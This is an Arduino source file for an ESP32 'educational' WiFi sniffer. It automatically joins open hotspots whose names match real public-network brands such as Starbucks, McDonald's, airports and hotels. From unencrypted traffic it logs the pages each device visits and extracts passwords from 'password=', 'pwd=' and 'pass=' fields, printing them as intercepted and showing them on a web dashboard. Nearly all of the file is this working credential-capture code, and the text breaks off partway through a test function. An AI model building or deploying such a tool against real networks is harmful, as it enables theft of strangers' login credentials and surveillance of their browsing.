// ESP32 WiFi Packet Sniffer
// Educational tool for teaching network security
// Captures and displays WiFi packets in real-time
// Use this as a SECOND ESP32 device to sniff packets from the first device

#include <WiFi.h>
#include <WebServer.h>
#include <esp_wifi.h>
#include <esp_err.h>
#include <esp_log.h>

// Target hotspot to join (must match the server device)
// IMPORTANT: Now supports multiple hotspot names automatically!
const char* targetSsid = NULL; // Will be auto-detected
const char* targetPass = NULL; // Open WiFi - no password

// List of possible hotspot names to look for
const char* possibleSsids[] = {
  "FreeCafeWiFi",
  "Airport_WiFi_Free", 
  "Hotel_Guest_Network",
  "Starbucks_WiFi",
  "McDonald's_Free_WiFi",
  "Library_Public_WiFi",
  "CoffeeShop_Guest",
  "Mall_Free_Internet",
  "University_Guest",
  "Restaurant_WiFi",
  "ESP32-Security-Demo",
  "Free_WiFi_Here",
  "Guest_Network",
  "Public_WiFi",
  "Campus_WiFi"
};

const int numPossibleSsids = sizeof(possibleSsids) / sizeof(possibleSsids[0]);

// Web server on standard HTTP port
WebServer server(80);

// LED pin for visual feedback
const int LED_PIN = 5;

// Packet capture variables
struct PacketInfo {
  String timestamp;
  String source_mac;
  String dest_mac;
  String ssid;
  int rssi;
  int channel;
  String packet_type;
  String data_preview;
  bool is_encrypted;
  String payload_data;  // For educational display
};

// Store captured packets (circular buffer)
#define MAX_PACKETS 100
PacketInfo captured_packets[MAX_PACKETS];
int packet_count = 0;
int packet_index = 0;

// Sniffer state
bool sniffer_active = false;
int current_channel = 1;
IPAddress localIp;
// Filters
volatile bool filter_http_only = false; // temporarily disabled for debugging
volatile bool filter_hide_beacons = false; // temporarily disabled to see all packets

// Page tracking for throttled output
String last_tracked_page = "";
unsigned long last_page_track_time = 0;
const unsigned long PAGE_TRACK_THROTTLE_MS = 5000; // 5 seconds

// Password throttling to prevent duplicate captures
String last_captured_password = "";
unsigned long last_password_time = 0;
const unsigned long PASSWORD_THROTTLE_MS = 2000; // 2 seconds

// Forward declarations for route handlers and callback
void handleRoot();
void handleStartSniffer();
void handleStopSniffer();
void handleGetPackets();
void handleGetStats();
void handleSetChannel();
void handleClearPackets();
void handleNotFound();
void packetSniffer(void* buf, wifi_promiscuous_pkt_type_t type);
String macToString(uint8_t* mac);
String extractSSID(uint8_t* data, int len);
const char* findAvailableHotspot();
bool connectToHotspot(const char* ssid);
void handleTestPassword();

// HTML for the packet sniffer interface
const char* snifferPage = R"HTML(
<!DOCTYPE html>
<html>
<head>
    <title>ESP32 WiFi Packet Sniffer</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { 
            font-family: 'Courier New', monospace; 
            background: #1a1a1a; 
            color: #00ff00; 
            margin: 0; 
            padding: 20px; 
            min-height: 100vh;
        }
        .header { 
            background: #2d2d2d; 
            padding: 20px; 
            border-radius: 10px; 
            margin-bottom: 20px;
            border: 2px solid #00ff00;
        }
        .controls { 
            background: #2d2d2d; 
            padding: 15px; 
            border-radius: 10px; 
            margin-bottom: 20px;
            border: 1px solid #00ff00;
        }
        .packet-list { 
            background: #1a1a1a; 
            border: 2px solid #00ff00; 
            border-radius: 10px; 
            padding: 15px; 
            max-height: 60vh; 
            overflow-y: auto;
        }
        .packet-item { 
            background: #2d2d2d; 
            margin: 10px 0; 
            padding: 15px; 
            border-radius: 5px; 
            border-left: 4px solid #00ff00;
            font-size: 12px;
        }
        .packet-header { 
            font-weight: bold; 
            color: #ffff00; 
            margin-bottom: 5px;
        }
        .packet-details { 
            color: #00ffff; 
            margin: 5px 0;
        }
        .encrypted { 
            color: #ff6b6b; 
        }
        .unencrypted { 
            color: #51cf66; 
        }
        .password-found {
            background: #ff6b6b;
            color: white;
            padding: 5px;
            border-radius: 3px;
            font-weight: bold;
        }
        button { 
            background: #00ff00; 
            color: #000; 
            border: none; 
            padding: 10px 20px; 
            border-radius: 5px; 
            cursor: pointer; 
            margin: 5px;
            font-weight: bold;
        }
        button:hover { 
            background: #00cc00; 
        }
        .stop { 
            background: #ff6b6b; 
            color: white; 
        }
        .stop:hover { 
            background: #ff5252; 
        }
        .status { 
            display: inline-block; 
            padding: 5px 10px; 
            border-radius: 15px; 
            font-weight: bold;
        }
        .active { 
            background: #51cf66; 
            color: #000; 
        }
        .inactive { 
            background: #ff6b6b; 
            color: white; 
        }
        .channel-selector {
            margin: 10px 0;
        }
        select {
            background: #2d2d2d;
            color: #00ff00;
            border: 1px solid #00ff00;
            padding: 5px;
            border-radius: 3px;
        }
        .stats {
            background: #2d2d2d;
            padding: 10px;
            border-radius: 5px;
            margin: 10px 0;
            border: 1px solid #00ff00;
        }
    </style>
</head>
<body>
    <div class="header">
        <h1>ESP32 WiFi Packet Sniffer</h1>
        <p>Educational tool for network security analysis</p>
        <div class="status" id="status">INACTIVE</div>
    </div>
    
    <div class="controls">
        <button onclick="startSniffer()">Start Sniffing</button>
        <button onclick="stopSniffer()" class="stop">Stop Sniffing</button>
        <button onclick="clearPackets()">Clear Packets</button>
        <button onclick="location.reload()">Refresh</button>
        
        <div style="margin-top:10px;">
            <label><input type="checkbox" id="hideBeacons" checked onchange="applyFilters()"> Hide Beacon frames</label>
            <label style="margin-left:15px;"><input type="checkbox" id="httpOnly" checked onchange="applyFilters()"> Show only port 80</label>
        </div>
        <div class="channel-selector">
            <label>Channel: </label>
            <select id="channel" onchange="changeChannel()">
                <option value="1">1 (2412 MHz)</option>
                <option value="2">2 (2417 MHz)</option>
                <option value="3">3 (2422 MHz)</option>
                <option value="4">4 (2427 MHz)</option>
                <option value="5">5 (2432 MHz)</option>
                <option value="6">6 (2437 MHz)</option>
                <option value="7">7 (2442 MHz)</option>
                <option value="8">8 (2447 MHz)</option>
                <option value="9">9 (2452 MHz)</option>
                <option value="10">10 (2457 MHz)</option>
                <option value="11">11 (2462 MHz)</option>
            </select>
        </div>
    </div>
    
    <div class="stats" id="stats">
        <strong>Statistics:</strong> Packets: 0 | Channel: 1 | Status: Inactive
    </div>
    
    <div class="packet-list" id="packetList">
        <div style="text-align: center; color: #666;">
            No packets captured yet. Click "Start Sniffing" to begin.<br>
            <strong>Educational Note:</strong> This sniffer will capture packets from the connected hotspot network.
        </div>
    </div>
    
    <script>
        let isSniffing = false;
        let refreshInterval;
        
        function startSniffer() {
            if (isSniffing) return;
            
            fetch('/start_sniffer', {method: 'POST'})
            .then(response => response.text())
            .then(data => {
                document.getElementById('status').textContent = 'ACTIVE';
                document.getElementById('status').className = 'status active';
                isSniffing = true;
                refreshInterval = setInterval(updatePackets, 1000);
            });
        }
        
        function stopSniffer() {
            if (!isSniffing) return;
            
            fetch('/stop_sniffer', {method: 'POST'})
            .then(response => response.text())
            .then(data => {
                document.getElementById('status').textContent = 'INACTIVE';
                document.getElementById('status').className = 'status inactive';
                isSniffing = false;
                clearInterval(refreshInterval);
            });
        }
        
        function changeChannel() {
            const channel = document.getElementById('channel').value;
            fetch('/set_channel?ch=' + channel, {method: 'POST'});
        }
        
        function clearPackets() {
            fetch('/clear_packets', {method: 'POST'})
            .then(response => response.text())
            .then(data => {
                document.getElementById('packetList').innerHTML = 
                    '<div style="text-align: center; color: #666;">Packets cleared.</div>';
            });
        }
        
        function updatePackets() {
            fetch('/get_packets')
            .then(response => response.text())
            .then(data => {
                document.getElementById('packetList').innerHTML = data;
            });
            
            fetch('/get_stats')
            .then(response => response.text())
            .then(data => {
                document.getElementById('stats').innerHTML = data;
            });
        }
        function applyFilters() {
            const hb = document.getElementById('hideBeacons').checked ? 1 : 0;
            const http = document.getElementById('httpOnly').checked ? 1 : 0;
            fetch(`/set_filters?beacons=${hb}&http=${http}`, {method:'POST'})
                .then(()=>updatePackets());
        }
        
        // Auto-refresh every 2 seconds when active
        setInterval(() => {
            if (isSniffing) {
                updatePackets();
            }
        }, 2000);
    </script>
</body>
</html>
)HTML";

// Packet sniffer callback function
void packetSniffer(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (!sniffer_active) return;
  
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  wifi_pkt_rx_ctrl_t* ctrl = (wifi_pkt_rx_ctrl_t*)&pkt->rx_ctrl;
  int length = ctrl->sig_len;

  // Initialize packet info
  PacketInfo packet;
  packet.timestamp = String(millis());
  packet.rssi = ctrl->rssi;
  packet.channel = current_channel;

  // Parse MAC addresses
  if (length >= 12) {
    uint8_t* data = pkt->payload;
    packet.dest_mac = macToString(data);
    packet.source_mac = macToString(data + 6);
  } else {
    packet.dest_mac = "Unknown";
    packet.source_mac = "Unknown";
  }
  
  // Process data frames for password detection
  if (length >= 24) {
    uint8_t* data = pkt->payload;
    uint8_t frameType = (data[0] & 0x0C) >> 2;
    
    if (frameType == 2) { // Data frame
      packet.packet_type = "Data";
      packet.is_encrypted = (data[1] & 0x40) != 0;
      
      // Extract packet data preview (first 50 bytes as hex)
      packet.data_preview = "";
      int previewLen = min(length, 50);
      for (int i = 0; i < previewLen; i++) {
        if (data[i] < 16) packet.data_preview += "0";
        packet.data_preview += String(data[i], HEX);
        packet.data_preview += " ";
      }
      
      // Extract ASCII payload for unencrypted packets
      if (!packet.is_encrypted) {
        packet.payload_data = "";
        for (int i = 0; i < length && i < 200; i++) {
          char c = data[i];
          if (c >= 32 && c <= 126) { // Printable ASCII
            packet.payload_data += c;
          } else if (c == '\r' || c == '\n') {
            packet.payload_data += c;
          } else {
            packet.payload_data += '.';
          }
        }
      }
      
      // Only process unencrypted frames for password detection and page tracking
      if (!packet.is_encrypted) {
        // Look for HTTP requests to track web pages
        String httpRequest = "";
        String hostHeader = "";
        bool foundHttp = false;
        
        // Look for GET requests
        for (int i = 0; i < length - 3; i++) {
          if (data[i] == 'G' && data[i+1] == 'E' && data[i+2] == 'T' && data[i+3] == ' ') {
            foundHttp = true;
            // Found GET request, extract the path
            int pathStart = i + 4;
            int pathEnd = pathStart;
            while (pathEnd < length && data[pathEnd] != ' ' && data[pathEnd] != '?' && data[pathEnd] != '\r' && data[pathEnd] != '\n') {
              httpRequest += (char)data[pathEnd];
              pathEnd++;
            }
            break;
          }
        }
        
        // Look for POST requests
        if (!foundHttp) {
          for (int i = 0; i < length - 3; i++) {
            if (data[i] == 'P' && data[i+1] == 'O' && data[i+2] == 'S' && data[i+3] == 'T') {
              foundHttp = true;
              httpRequest = "POST request detected";
              break;
            }
          }
        }
        
        if (foundHttp) {
          // Look for Host header to get the full domain
          for (int j = 0; j < length - 5; j++) {
            if (data[j] == 'H' && data[j+1] == 'o' && data[j+2] == 's' && data[j+3] == 't' && data[j+4] == ':') {
              // Found Host header, extract the domain
              int hostStart = j + 5;
              while (hostStart < length && (data[hostStart] == ' ' || data[hostStart] == '\t')) {
                hostStart++; // Skip whitespace
              }
              int hostEnd = hostStart;
              while (hostEnd < length && data[hostEnd] != '\r' && data[hostEnd] != '\n') {
                hostHeader += (char)data[hostEnd];
                hostEnd++;
              }
              break;
            }
          }
          
          // Combine host and path for full URL
          String fullUrl = hostHeader + httpRequest;
          if (hostHeader.length() == 0) {
            fullUrl = "unknown-host" + httpRequest;
          }
          
          // Track this page request (throttled to once per 5 seconds per page)
          unsigned long currentTime = millis();
          if (fullUrl != last_tracked_page || (currentTime - last_page_track_time) > PAGE_TRACK_THROTTLE_MS) {
            Serial.print("\033[1;35mWEB PAGE REQUEST: \033[0m");
            Serial.print(fullUrl);
            Serial.print("\033[1;36m from \033[0m");
            Serial.println(packet.source_mac);
            last_tracked_page = fullUrl;
            last_page_track_time = currentTime;
          }
        }
        
        // Look for password patterns (case insensitive)
        bool passwordFound = false;
        
        // Pattern 1: password=
        for (int i = 0; i < length - 8 && !passwordFound; i++) {
          if ((data[i] == 'p' || data[i] == 'P') && 
              (data[i+1] == 'a' || data[i+1] == 'A') && 
              (data[i+2] == 's' || data[i+2] == 'S') && 
              (data[i+3] == 's' || data[i+3] == 'S') &&
              (data[i+4] == 'w' || data[i+4] == 'W') && 
              (data[i+5] == 'o' || data[i+5] == 'O') && 
              (data[i+6] == 'r' || data[i+6] == 'R') && 
              (data[i+7] == 'd' || data[i+7] == 'D') &&
              data[i+8] == '=') {
            
            // Extract password value with better boundary detection
            String password = "";
            int start = i + 9;
            while (start < length && data[start] != '&' && data[start] != ' ' && data[start] != '\r' && data[start] != '\n' && data[start] != '\0') {
              // Only add printable ASCII characters
              if (data[start] >= 32 && data[start] <= 126) {
                password += (char)data[start];
              } else {
                // Stop at first non-printable character
                break;
              }
              start++;
            }
            
            // Check for duplicate password capture (throttling)
            unsigned long currentTime = millis();
            if (password != last_captured_password || (currentTime - last_password_time) > PASSWORD_THROTTLE_MS) {
              Serial.print("\033[1;33mPassword pattern found! \033[0m");
              Serial.print("\033[1;31mPASSWORD INTERCEPTED!\033[0m");
              Serial.print("\033[1;36m Time: \033[0m");
              Serial.print(millis());
              Serial.print("\033[1;36m | Source: \033[0m");
              Serial.print(packet.source_mac);
              Serial.print("\033[1;36m | Dest: \033[0m");
              Serial.print(packet.dest_mac);
              Serial.print("\033[1;31m | Password: \033[0m");
              Serial.print(password);
              Serial.print("\033[1;36m | RSSI: \033[0m");
              Serial.print(ctrl->rssi);
              Serial.print("\033[1;36m | Ch: \033[0m");
              Serial.println(current_channel);
              
              // Update throttling variables
              last_captured_password = password;
              last_password_time = currentTime;
            }
            
            // Store password in packet data for web display
            packet.payload_data = "PASSWORD CAPTURED: " + password;
            passwordFound = true;
          }
        }
        
        // Pattern 2: pwd=
        if (!passwordFound) {
          for (int i = 0; i < length - 3; i++) {
            if ((data[i] == 'p' || data[i] == 'P') && 
                (data[i+1] == 'w' || data[i+1] == 'W') && 
                (data[i+2] == 'd' || data[i+2] == 'D') &&
                data[i+3] == '=') {
              
              String password = "";
              int start = i + 4;
              while (start < length && data[start] != '&' && data[start] != ' ' && data[start] != '\r' && data[start] != '\n' && data[start] != '\0') {
                // Only add printable ASCII characters
                if (data[start] >= 32 && data[start] <= 126) {
                  password += (char)data[start];
                } else {
                  // Stop at first non-printable character
                  break;
                }
                start++;
              }
              
              // Check for duplicate password capture (throttling)
              unsigned long currentTime = millis();
              if (password != last_captured_password || (currentTime - last_password_time) > PASSWORD_THROTTLE_MS) {
                Serial.print("\033[1;33mPWD pattern found! \033[0m");
                Serial.println("\033[1;31mPWD INTERCEPTED: \033[0m" + password);
                
                // Update throttling variables
                last_captured_password = password;
                last_password_time = currentTime;
              }
              
              packet.payload_data = "PWD CAPTURED: " + password;
              passwordFound = true;
              break;
            }
          }
        }
        
        // Pattern 3: pass=
        if (!passwordFound) {
          for (int i = 0; i < length - 4; i++) {
            if ((data[i] == 'p' || data[i] == 'P') && 
                (data[i+1] == 'a' || data[i+1] == 'A') && 
                (data[i+2] == 's' || data[i+2] == 'S') && 
                (data[i+3] == 's' || data[i+3] == 'S') &&
                data[i+4] == '=') {
              
              String password = "";
              int start = i + 5;
              while (start < length && data[start] != '&' && data[start] != ' ' && data[start] != '\r' && data[start] != '\n' && data[start] != '\0') {
                // Only add printable ASCII characters
                if (data[start] >= 32 && data[start] <= 126) {
                  password += (char)data[start];
                } else {
                  // Stop at first non-printable character
                  break;
                }
                start++;
              }
              
              // Check for duplicate password capture (throttling)
              unsigned long currentTime = millis();
              if (password != last_captured_password || (currentTime - last_password_time) > PASSWORD_THROTTLE_MS) {
                Serial.print("\033[1;33mPASS pattern found! \033[0m");
                Serial.println("\033[1;31mPASS INTERCEPTED: \033[0m" + password);
                
                // Update throttling variables
                last_captured_password = password;
                last_password_time = currentTime;
              }
              
              packet.payload_data = "PASS CAPTURED: " + password;
              passwordFound = true;
              break;
            }
          }
        }
        
      }
    } else {
      packet.packet_type = "Other";
    }
  } else {
    packet.packet_type = "Unknown";
  }
  
  // Process management frames (beacons, probe requests, etc.)
  if (length >= 24) {
    uint8_t* data = pkt->payload;
    uint8_t frameType = (data[0] & 0x0C) >> 2;
    
    if (frameType == 0) { // Management frame
      uint8_t subtype = (data[0] & 0xF0) >> 4;
      
      switch (subtype) {
        case 0x08: // Beacon
          packet.packet_type = "Beacon";
          packet.ssid = extractSSID(data, length);
          break;
        case 0x04: // Probe Request
          packet.packet_type = "Probe Request";
          packet.ssid = extractSSID(data, length);
          break;
        case 0x05: // Probe Response
          packet.packet_type = "Probe Response";
          packet.ssid = extractSSID(data, length);
          break;
        case 0x00: // Association Request
          packet.packet_type = "Association Request";
          break;
        case 0x01: // Association Response
          packet.packet_type = "Association Response";
          break;
        case 0x02: // Reassociation Request
          packet.packet_type = "Reassociation Request";
          break;
        case 0x03: // Reassociation Response
          packet.packet_type = "Reassociation Response";
          break;
        case 0x0A: // Disassociation
          packet.packet_type = "Disassociation";
          break;
        case 0x0B: // Authentication
          packet.packet_type = "Authentication";
          break;
        case 0x0C: // Deauthentication
          packet.packet_type = "Deauthentication";
          break;
        default:
          packet.packet_type = "Management";
          break;
      }
      
      // Extract data preview for management frames
      packet.data_preview = "";
      int previewLen = min(length, 30);
      for (int i = 0; i < previewLen; i++) {
        if (data[i] < 16) packet.data_preview += "0";
        packet.data_preview += String(data[i], HEX);
        packet.data_preview += " ";
      }
    }
  }
  
  // Store packet in circular buffer
  captured_packets[packet_index] = packet;
  packet_index = (packet_index + 1) % MAX_PACKETS;
  if (packet_count < MAX_PACKETS) packet_count++;
}

void setup() {
  // Initialize serial communication
  Serial.begin(115200);
  delay(1000);
  
  // Initialize LED pin
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, LOW);
  
  Serial.println("\n\033[1;32m=== ESP32 WiFi Packet Sniffer (STA) ===\033[0m");
  Serial.println("\033[1;36mEducational tool for network security analysis\033[0m");
  Serial.println("\033[1;33mStudents can see WiFi packets in real-time!\033[0m");
  
  // Connect as a station to the hotspot created by the server device
  WiFi.mode(WIFI_STA);
  WiFi.persistent(false);
  WiFi.disconnect(true, true);
  delay(200);
  WiFi.setSleep(false);
  WiFi.setAutoReconnect(true);
  WiFi.setHostname("ESP32-Sniffer");
  
  // Enable promiscuous mode BEFORE connecting to capture all traffic
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&packetSniffer);
  
  Serial.println("Promiscuous mode enabled - callback registered");

  // Set country to allow channels 1-11 and consistent power limits
  wifi_country_t country = {"US", 1, 11, WIFI_COUNTRY_POLICY_MANUAL};
  esp_wifi_set_country(&country);

  // Enable common PHY protocols (b/g/n)
  esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);

  // Optional: Increase TX power (range)
  WiFi.setTxPower(WIFI_POWER_19_5dBm);
  // Auto-detect and connect to available hotspot
  Serial.println("\033[1;34mScanning for available hotspots...\033[0m");
  const char* detectedSsid = findAvailableHotspot();
  
  if (detectedSsid == NULL) {
    Serial.println("\033[1;31m✗ No compatible hotspots found!\033[0m");
    Serial.println("\033[1;33mMake sure at least one ESP32 hotspot is running nearby.\033[0m");
    return;
  }
  
  targetSsid = detectedSsid;
  Serial.print("\033[1;32m✓ Found compatible hotspot: \033[0m");
  Serial.println(targetSsid);
  
  Serial.print("\033[1;34mConnecting to target hotspot: \033[0m");
  Serial.println(targetSsid);
  WiFi.begin(targetSsid, targetPass);
  unsigned long start = millis();
  wl_status_t lastStatus = WL_DISCONNECTED;
  while (WiFi.status() != WL_CONNECTED && millis() - start < 20000) {
    wl_status_t s = WiFi.status();
    if (s != lastStatus) {
      Serial.print("Status: "); Serial.println((int)s);
      lastStatus = s;
    }
    delay(250);
    Serial.print(".");
  }
  Serial.println();
  if (WiFi.status() != WL_CONNECTED) {
    Serial.println("Failed to connect to target hotspot.");
    Serial.println("Tip: Ensure AP is on channels 1-11 and close by.");
    return;
  }
  localIp = WiFi.localIP();
  Serial.println("\033[1;32m✓ Connected as STA to target hotspot!\033[0m");
  Serial.print("\033[1;36mLocal IP: \033[0m");
  Serial.println(localIp);
  current_channel = WiFi.channel();
  Serial.print("\033[1;36mChannel: \033[0m");
  Serial.println(current_channel);
  
  // Ensure promiscuous capture is locked to the AP channel
  esp_wifi_set_channel(current_channel, WIFI_SECOND_CHAN_NONE);
  
  // CRITICAL: Re-enable promiscuous mode after connection (it gets disabled during STA connection)
  Serial.println("\033[1;33mRe-enabling promiscuous mode after connection...\033[0m");
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&packetSniffer);
  
  // Set up packet filter for all frame types
  wifi_promiscuous_filter_t filter = {};
  filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_CTRL | WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&filter);
  
  // Verify promiscuous mode is active
  bool promiscuous_active = false;
  esp_wifi_get_promiscuous(&promiscuous_active);
  Serial.print("\033[1;32m✓ Promiscuous mode: \033[0m");
  Serial.println(promiscuous_active ? "\033[1;32mACTIVE\033[0m" : "\033[1;31mINACTIVE\033[0m");
  
  sniffer_active = true; // auto-start sniffing
  
  // Set up web server routes
  server.on("/", handleRoot);
  server.on("/start_sniffer", handleStartSniffer);
  server.on("/stop_sniffer", handleStopSniffer);
  server.on("/get_packets", handleGetPackets);
  server.on("/get_stats", handleGetStats);
  server.on("/set_channel", handleSetChannel);
  server.on("/set_filters", handleSetFilters);
  server.on("/clear_packets", handleClearPackets);
  server.on("/test", handleTestPassword);
  server.onNotFound(handleNotFound);
  
  // Start the server
  server.begin();
  Serial.println("\033[1;32m✓ HTTP server started on port 80\033[0m");
  Serial.println("\033[1;32m✓ Sniffing ACTIVE in STA mode on target AP channel\033[0m");
  Serial.println("\033[1;35mReady for students to connect and analyze packets!\033[0m");
  
  // Blink LED to indicate ready
  for(int i = 0; i < 3; i++) {
    digitalWrite(LED_PIN, HIGH);
    delay(200);
    digitalWrite(LED_PIN, LOW);
    delay(200);
  }
}

// Helper function to convert MAC address to string
String macToString(uint8_t* mac) {
  String result = "";
  for (int i = 0; i < 6; i++) {
    if (mac[i] < 16) result += "0";
    result += String(mac[i], HEX);
    if (i < 5) result += ":";
  }
  return result;
}

// Helper function to extract SSID from beacon frame
String extractSSID(uint8_t* data, int len) {
  // Skip to SSID element (after fixed parameters)
  int offset = 36; // Beacon frame fixed parameters length
  while (offset < len - 1) {
    if (data[offset] == 0) { // SSID element ID
      int ssidLen = data[offset + 1];
      if (ssidLen > 0 && offset + 2 + ssidLen <= len) {
        String ssid = "";
        for (int i = 0; i < ssidLen; i++) {
          char c = data[offset + 2 + i];
          if (c >= 32 && c <= 126) { // Printable characters
            ssid += c;
          }
        }
        return ssid;
      }
    }
    offset += data[offset + 1] + 2; // Move to next element
  }
  return "";
}

void loop() {
  // Handle web server requests
  server.handleClient();
  
  // Blink LED every 2 seconds to show it's running
  static unsigned long lastBlink = 0;
  if (millis() - lastBlink > 2000) {
    digitalWrite(LED_PIN, !digitalRead(LED_PIN));
    lastBlink = millis();
  }
  
  // Print status every 30 seconds
  static unsigned long lastStatus = 0;
  if (millis() - lastStatus > 30000) {
    Serial.print("\033[1;36mStatus: \033[0m");
    Serial.print("\033[1;32mPackets: \033[0m");
    Serial.print(packet_count);
    Serial.print("\033[1;36m | Channel: \033[0m");
    Serial.print(current_channel);
    Serial.print("\033[1;36m | Connected to: \033[0m");
    Serial.println(targetSsid ? targetSsid : "None");
    lastStatus = millis();
  }
}

// Handle root page
void handleRoot() {
  Serial.println("Client connected to packet sniffer interface");
  server.send(200, "text/html", snifferPage);
}

// Handle start sniffer request
void handleStartSniffer() {
  if (!sniffer_active) {
    sniffer_active = true;
    
    // Initialize WiFi in promiscuous mode
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&packetSniffer);
    
    Serial.println("Packet sniffer started!");
    server.send(200, "text/plain", "Sniffer started");
  } else {
    server.send(200, "text/plain", "Sniffer already active");
  }
}

// Handle stop sniffer request
void handleStopSniffer() {
  if (sniffer_active) {
    sniffer_active = false;
    esp_wifi_set_promiscuous(false);
    
    Serial.println("Packet sniffer stopped!");
    server.send(200, "text/plain", "Sniffer stopped");
  } else {
    server.send(200, "text/plain", "Sniffer already stopped");
  }
}

// Handle get packets request
void handleGetPackets() {
  String html = "";
  
  if (packet_count == 0) {
    html = "<div style='text-align: center; color: #666;'>No packets captured yet. Click 'Start Sniffing' to begin.</div>";
  } else {
    // Display packets in reverse order (newest first)
    int start = (packet_index - packet_count + MAX_PACKETS) % MAX_PACKETS;
    for (int i = 0; i < packet_count; i++) {
      int idx = (start + i) % MAX_PACKETS;
      PacketInfo& pkt = captured_packets[idx];
      
      html += "<div class='packet-item'>";
      html += "<div class='packet-header'>";
      html += pkt.packet_type;
      if (pkt.ssid.length() > 0) {
        html += " - SSID: " + pkt.ssid;
      }
      html += "</div>";
      
      html += "<div class='packet-details'>";
      html += "From: " + pkt.source_mac + " -> To: " + pkt.dest_mac + "<br>";
      html += "RSSI: " + String(pkt.rssi) + "dBm | Channel: " + String(pkt.channel) + "<br>";
      html += "Time: " + pkt.timestamp + "ms<br>";
      
      if (pkt.packet_type.indexOf("Data") >= 0) {
        html += "Encryption: <span class='" + String(pkt.is_encrypted ? "encrypted" : "unencrypted") + "'>";
        html += pkt.is_encrypted ? "Encrypted" : "Unencrypted";
        html += "</span><br>";
      }
      
      html += "Data: " + pkt.data_preview + "<br>";
      if (pkt.payload_data.length() > 0) {
        if (pkt.payload_data.indexOf("PASSWORD CAPTURED") >= 0) {
          html += "<span class='password-found'>" + pkt.payload_data + "</span>";
        } else {
          html += "ASCII: " + pkt.payload_data;
        }
      }
      html += "</div></div>";
    }
  }
  
  server.send(200, "text/html", html);
}

// Handle get stats request
void handleGetStats() {
  String stats = "<strong>Statistics:</strong> ";
  stats += "Packets: " + String(packet_count) + " | ";
  stats += "Channel: " + String(current_channel) + " | ";
  stats += "Status: " + String(sniffer_active ? "Active" : "Inactive");
  stats += " | Connected to: " + String(targetSsid ? targetSsid : "None");
  stats += " | Filters: ";
  stats += filter_hide_beacons ? "HideBeacons" : "BeaconsOn";
  stats += ", ";
  stats += filter_http_only ? "Port80Only" : "AllData";
  server.send(200, "text/html", stats);
}

// Handle set channel request
void handleSetChannel() {
  if (server.hasArg("ch")) {
    int newChannel = server.arg("ch").toInt();
    if (newChannel >= 1 && newChannel <= 11) {
      current_channel = newChannel;
      esp_wifi_set_channel(newChannel, WIFI_SECOND_CHAN_NONE);
      Serial.println("📡 Switched to channel " + String(newChannel));
      server.send(200, "text/plain", "Channel set to " + String(newChannel));
    } else {
      server.send(400, "text/plain", "Invalid channel");
    }
  } else {
    server.send(400, "text/plain", "No channel specified");
  }
}

// Handle filter settings
void handleSetFilters() {
  if (server.hasArg("beacons")) {
    filter_hide_beacons = server.arg("beacons") == "1";
  }
  if (server.hasArg("http")) {
    filter_http_only = server.arg("http") == "1";
  }
  Serial.print("Filters -> HideBeacons: "); Serial.print(filter_hide_beacons);
  Serial.print(" HTTPOnly: "); Serial.println(filter_http_only);
  server.send(200, "text/plain", "OK");
}

// Handle clear packets request
void handleClearPackets() {
  packet_count = 0;
  packet_index = 0;
  Serial.println("Packets cleared");
  server.send(200, "text/plain", "Packets cleared");
}

// Handle 404 errors
void handleNotFound() {
  String message = "File Not Found\n\n";
  message += "URI: ";
  message += server.uri();
  message += "\nMethod: ";
  message += (server.method() == HTTP_GET) ? "GET" : "POST";
  message += "\nArguments: ";
  message += server.args();
  message += "\n";
  for (uint8_t i = 0; i < server.args(); i++) {
    message += " " + server.argName(i) + ": " + server.arg(i) + "\n";
  }
  server.send(404, "text/plain", message);
}

// Auto-detect available hotspots from our list
const char* findAvailableHotspot() {
  int n = WiFi.scanNetworks();
  Serial.print("\033[1;36mFound \033[0m");
  Serial.print(n);
  Serial.println("\033[1;36m networks total\033[0m");
  
  // Look for each of our possible SSIDs
  for (int i = 0; i < numPossibleSsids; i++) {
    const char* candidateSsid = possibleSsids[i];
    
    for (int j = 0; j < n; j++) {
      String scannedSsid = WiFi.SSID(j);
      if (scannedSsid.equals(candidateSsid)) {
        Serial.print("\033[1;32m✓ Found compatible hotspot: \033[0m");
        Serial.print(candidateSsid);
        Serial.print("\033[1;36m on channel \033[0m");
        Serial.print(WiFi.channel(j));
        Serial.print("\033[1;36m RSSI: \033[0m");
        Serial.println(WiFi.RSSI(j));
        return candidateSsid;
      }
    }
  }
  
  Serial.println("\033[1;31m✗ No compatible hotspots found\033[0m");
  Serial.println("\033[1;33mAvailable networks:\033[0m");
  for (int i = 0; i < n; i++) {
    Serial.print("\033[1;33m  - \033[0m");
    Serial.print(WiFi.SSID(i));
    Serial.print("\033[1;36m (Ch: \033[0m");
    Serial.print(WiFi.channel(i));
    Serial.print("\033[1;36m, RSSI: \033[0m");
    Serial.print(WiFi.RSSI(i));
    Serial.println("\033[1;36m)\033[0m");
  }
  
  return NULL;
}

// Connect to a specific hotspot
bool connectToHotspot(const char* ssid) {
  if (ssid == NULL) return false;
  
  WiFi.begin(ssid, targetPass);
  unsigned long start = millis();
  
  while (WiFi.status() != WL_CONNECTED && millis() - start < 15000) {
    delay(500);
    Serial.print(".");
  }
  
  if (WiFi.status() == WL_CONNECTED) {
    Serial.println();
    Serial.println("\033[1;32m✓ Connected successfully!\033[0m");
    return true;
  } else {
    Serial.println();
    Serial.println("\033[1;31m✗ Connection failed!\033[0m");
    return false;
  }
}

// Test password detection function
void handleTestPassword() {
  Serial.println("\033[1;33mTesting password detection...\033[0m");
  
  // Create a test packet with password data
  String testData = "POST /login HTTP/1.1\r\nHost: 192.168.4.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 25\r\n\r\npassword=testpass123&username=test";
  
  Serial.println("\033[1;36mTest data: \033[0m" + testData);
  
  // Simulate packet processing
  uint8_t* data = (uint8_t*)testData.c_str();
  int length = testData.length();
  
